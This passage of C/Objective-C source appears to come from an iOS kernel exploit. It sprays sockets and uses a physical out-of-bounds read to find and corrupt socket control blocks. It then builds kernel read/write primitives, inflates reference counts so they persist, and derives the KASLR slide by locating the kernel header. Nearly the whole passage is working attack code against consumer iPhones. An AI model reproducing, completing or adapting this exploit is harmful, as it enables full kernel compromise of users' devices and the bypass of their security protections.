			kr = mach_vm_allocate(mach_task_self(), &searchMappingAddress, searchMappingSize, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
			if (kr != KERN_SUCCESS) {
				printf("[-] mach_vm_allocate failed!!!\n");
				FAILURE(0);
			}
			for (int k = 0; k < searchMappingSize; k += PAGE_SIZE) {
				*(uint64_t *)(searchMappingAddress + k) = randomMarker;
			}
			[searchMappings addObject:@(searchMappingAddress)];
		}
		socketPorts = [NSMutableArray new];
		socketPcbIds = [NSMutableArray new];
		unsigned socketPortsCount = 0;
		#define OPEN_MAX 10240
		int maxfiles = OPEN_MAX * 3;
		int leeway = 4096 * 2;
		for (unsigned socketCount = 0; socketCount < (maxfiles - leeway); socketCount++) {
			mach_port_t port = spray_socket(socketPorts, socketPcbIds);
			if (port == -1) {
				printf("[-] Failed to spray sockets: %u\n", socketCount);
				break;
			} else {
				socketPortsCount++;
			}
		}
		uint64_t startPcbId = socketPcbIds.firstObject.unsignedLongLongValue;
		uint64_t endPcbId = socketPcbIds.lastObject.unsignedLongLongValue;
		printf("[i] socketPortsCount: %u\n", socketPortsCount);
		printf("[i] startPcbId: %llu\n", startPcbId);
		printf("[i] endPcbId: %llu\n", endPcbId);
		bool success = false;
		for (uint64_t s = 0; s < searchMappingNum; s++) {
			mach_vm_address_t searchMappingAddress = searchMappings[s].unsignedLongLongValue;
			printf("[i] looking in search mapping: %llu\n", s);
			mach_port_t memoryObject = 0;
			mach_vm_size_t memoryObjectSize = searchMappingSize;
			kr = mach_make_memory_entry_64(mach_task_self(), &memoryObjectSize, searchMappingAddress, VM_PROT_DEFAULT, &memoryObject, 0);
			if (kr != KERN_SUCCESS) {
				printf("[-] mach_make_memory_entry_64 failed!!!");
				FAILURE(0);
			}
			surface_mlock(searchMappingAddress, searchMappingSize);
		mach_vm_offset_t seekingOffset = 0;
		// Never let seekingOffset + pcSize cross the end of the memory object:
		// mach_vm_map() inside free_thread maps `pcSize` bytes at this object
		// offset and returns KERN_INVALID_ARGUMENT past the last page.
		uint64_t scanIters = 0;
		while (seekingOffset + pcSize <= searchMappingSize) {
			if ((scanIters++ & 0xFFF) == 0) {
				printf("[i] map %llu offset %#llx\n", s, (uint64_t)seekingOffset);
				fflush(stdout);
			}
			kr = physical_oob_read_mo(memoryObject, seekingOffset, OOB_SIZE, OOB_OFFSET, readBuffer);
				if (kr == KERN_SUCCESS) {
					if (find_and_corrupt_socket(memoryObject, seekingOffset, readBuffer, writeBuffer, targetInpGencntList, false) == KERN_SUCCESS) {
						success = true;
						break;
					}
				}
				seekingOffset += PAGE_SIZE;
			}
			printf("[i] map %llu exhausted (no usable PCB)\n", s);
			fflush(stdout);
			kr = mach_port_deallocate(mach_task_self(), memoryObject);
			if (kr != KERN_SUCCESS) {
				printf("[-] mach_port_deallocate failed!!!\n");
				FAILURE(0);
			}
			if (success == true) {
				break;
			}
			if (getenv("AX_DRYRUN") && s + 1 == searchMappingNum) {
				printf("[d] DRYRUN pass done: candidates=%d successReads=%d\n",
				       gDryRunCandidates, successReadCount);
				fflush(stdout);
				exit(0);
			}
		}
		sockets_release(socketPorts, socketPcbIds);
		for (uint64_t s = 0; s < searchMappingNum; s++) {
			mach_vm_address_t searchMappingAddress = searchMappings.lastObject.unsignedLongLongValue;
			[searchMappings removeLastObject];
			kr = mach_vm_deallocate(mach_task_self(), searchMappingAddress, searchMappingSize);
		}
		if (isA18Device) {
			surface_munlock(wiredMapping, wiredMappingSize);
		}
		if (success == true) {
			break;
		}
	}
}

void pe_v2(void)
{
	// TODO: Implement
}

void krw_sockets_leak_forever(void)
{
	uint64_t controlSocketAddr = early_kread64(controlSocketPcb + OFFSET_PCB_SOCKET);
	uint64_t rwSocketAddr = early_kread64(rwSocketPcb + OFFSET_PCB_SOCKET);

	if (!controlSocketAddr || !rwSocketAddr) {
		printf("[-] Couldn't find controlSocketAddr || rwSocketAddr\n");
		FAILURE(0);
	}

	uint64_t controlSocketSoCount = early_kread64(controlSocketAddr + OFFSET_SOCKET_SO_COUNT);
	uint64_t rwSocketSoCount = early_kread64(rwSocketAddr + OFFSET_SOCKET_SO_COUNT);
	early_kwrite64(controlSocketAddr + OFFSET_SOCKET_SO_COUNT, controlSocketSoCount + 0x0000100100001001);
	early_kwrite64(rwSocketAddr + OFFSET_SOCKET_SO_COUNT, rwSocketSoCount + 0x0000100100001001);

	early_kwrite64(rwSocketPcb + OFFSET_ICMP6FILT + 8, 0);
}

uint64_t kernel_base;
uint64_t kernel_slide;

int main(int argc, char* argv[])
{
	init_globals();
	struct utsname name;
	uname(&name);

	isA18Device = (bool)strstr(name.machine, "iPhone17,");

	if (isA18Device) {
		printf("[+] Running on A18 device\n");
		sleep(8);
		pe_init();
		pe_v2();
	}
	else {
		printf("[+] Running on non-A18 device\n");
		pe_init();
		pe_v1();
	}

	printf("[+] highestSuccessIdx: %d\n", highestSuccessIdx);
	printf("[+] successReadCount: %d\n", successReadCount);

	goSync = 0;
	raceSync = 1;
	pthread_join(freeThread, NULL);
	close(writeFd);
	close(readFd); 

	controlSocketPcb = early_kread64(rwSocketPcb + 0x20);
	{
		uint64_t gc = early_kread64(controlSocketPcb + 0x78);
		printf("[i] controlSocketPcb=%#llx gencnt=%#llx want=%#llx %s\n",
		       controlSocketPcb, gc, gControlGencnt,
		       gc == gControlGencnt ? "(match)" : "(MISMATCH)");
	}
	krw_sockets_leak_forever();

	uint64_t socketPtr = early_kread64(controlSocketPcb + OFFSET_PCB_SOCKET); // inpcb->socket
	//PRINT_VAR(socketPtr);
	uint64_t protoPtr = early_kread64(socketPtr + OFFSET_SO_PROTO); // socket->so_proto
	//PRINT_VAR(protoPtr);
	uint64_t textPtr = __xpaci(early_kread64(protoPtr + OFFSET_PR_INPUT)); // protosw->pr_input
	//PRINT_VAR(textPtr);

	printf("[i] chain: controlSocketPcb=%#llx socketPtr=%#llx protoPtr=%#llx pr_input=%#llx\n",
	       controlSocketPcb, socketPtr, protoPtr, textPtr);
	{
		/* Identity checks for the two structs we just walked.  struct socket
		 * has so_proto at +0x20 (socketvar.h, KERNEL_PRIVATE variant), and the
		 * private struct protosw keeps a self pointer at +0x18 plus
		 * pr_type/pr_protocol at +0x20.  Printing them turns "the chain broke"
		 * into "this field is wrong". */
		for (int i = 0; i < 5; i++) {
			printf("[d] socket+%#x = %#llx\n", i * 8, early_kread64(socketPtr + (uint64_t)i * 8));
		}
		for (int i = 0; i < 8; i++) {
			printf("[d] protosw+%#x = %#llx\n", i * 8, early_kread64(protoPtr + (uint64_t)i * 8));
		}
	}
    /* Derive the slide from the ICMPv6 protosw identity instead of from
     * pr_input.  in6protosw is the only struct protosw in the 22B83
     * kernelcache with pr_type=2 / pr_protocol=58, it lives at the fixed
     * static address 0xfffffff00a86fd58, and it carries a self pointer at
     * +0x18.  protoPtr - that address is the KASLR slide, with no PAC
     * guessing involved.  pr_input stays as the fallback. */
    {
        const uint64_t STATIC_KERNEL_BASE = 0xfffffff007004000ULL;
        const uint64_t STATIC_IN6PROTOSW  = 0xfffffff00a86fd58ULL;
        uint64_t protoCanon = __xpaci(protoPtr);
        uint64_t selfPtr = __xpaci(early_kread64(protoCanon + 0x18));
        uint64_t typeProto = early_kread64(protoCanon + 0x20);
        printf("[i] in6protosw check: canon=%#llx self=%#llx type=%#llx\n",
               protoCanon, selfPtr, typeProto);
        if (selfPtr == protoCanon && (typeProto & 0xFFFF) == 2 &&
            ((typeProto >> 16) & 0xFFFF) == 58) {
            kernel_base = STATIC_KERNEL_BASE + (protoCanon - STATIC_IN6PROTOSW);
            printf("[+] kernel_base from in6protosw: %#llx\n", kernel_base);
        } else {
            kernel_base = __xpaci(textPtr) & 0xFFFFFFFFFFFFC000ULL;
            printf("[!] in6protosw identity failed, falling back to pr_input: %#llx\n",
                   kernel_base);
        }
    }
    /* The original loop trusts pr_input blindly.  When the PCB chain lands on
     * the wrong object it walks user space forever (919 KB of "refused" lines
     * on 2026-12-12 14:04) instead of failing, so bound it and require the
     * candidate base to be a kernel address before every probe. */
    int baseProbe = 0;
    while (true) {
		//PRINT_VAR(kernel_base);
		if ((kernel_base & 0xFFFF000000000000ULL) != 0xFFFF000000000000ULL) {
			printf("[-] kernel_base left kernel space: %#llx (chain broken)\n", kernel_base);
			FAILURE(1);
		}
		if (baseProbe++ > 0x20000) {
			printf("[-] kernel_base search exhausted at %#llx\n", kernel_base);
			FAILURE(1);
		}
		if (early_kread64(kernel_base) == 0x100000cfeedfacf) {
			if (@available(iOS 16.0, *)) {
				if (early_kread64(kernel_base + 0x8) == 0xc00000002) {
					break;
				}
			}
			else {
				break;
			}
		}
		kernel_base -= PAGE_SIZE;
    }
    kernel_slide = kernel_base - 0xfffffff007004000;

	printf("early_kread64(%#llx) -> %#llx\n", kernel_base, early_kread64(kernel_base));

	printf("win??\n");
	fflush(stdout); sleep(1);

	return 0;
}
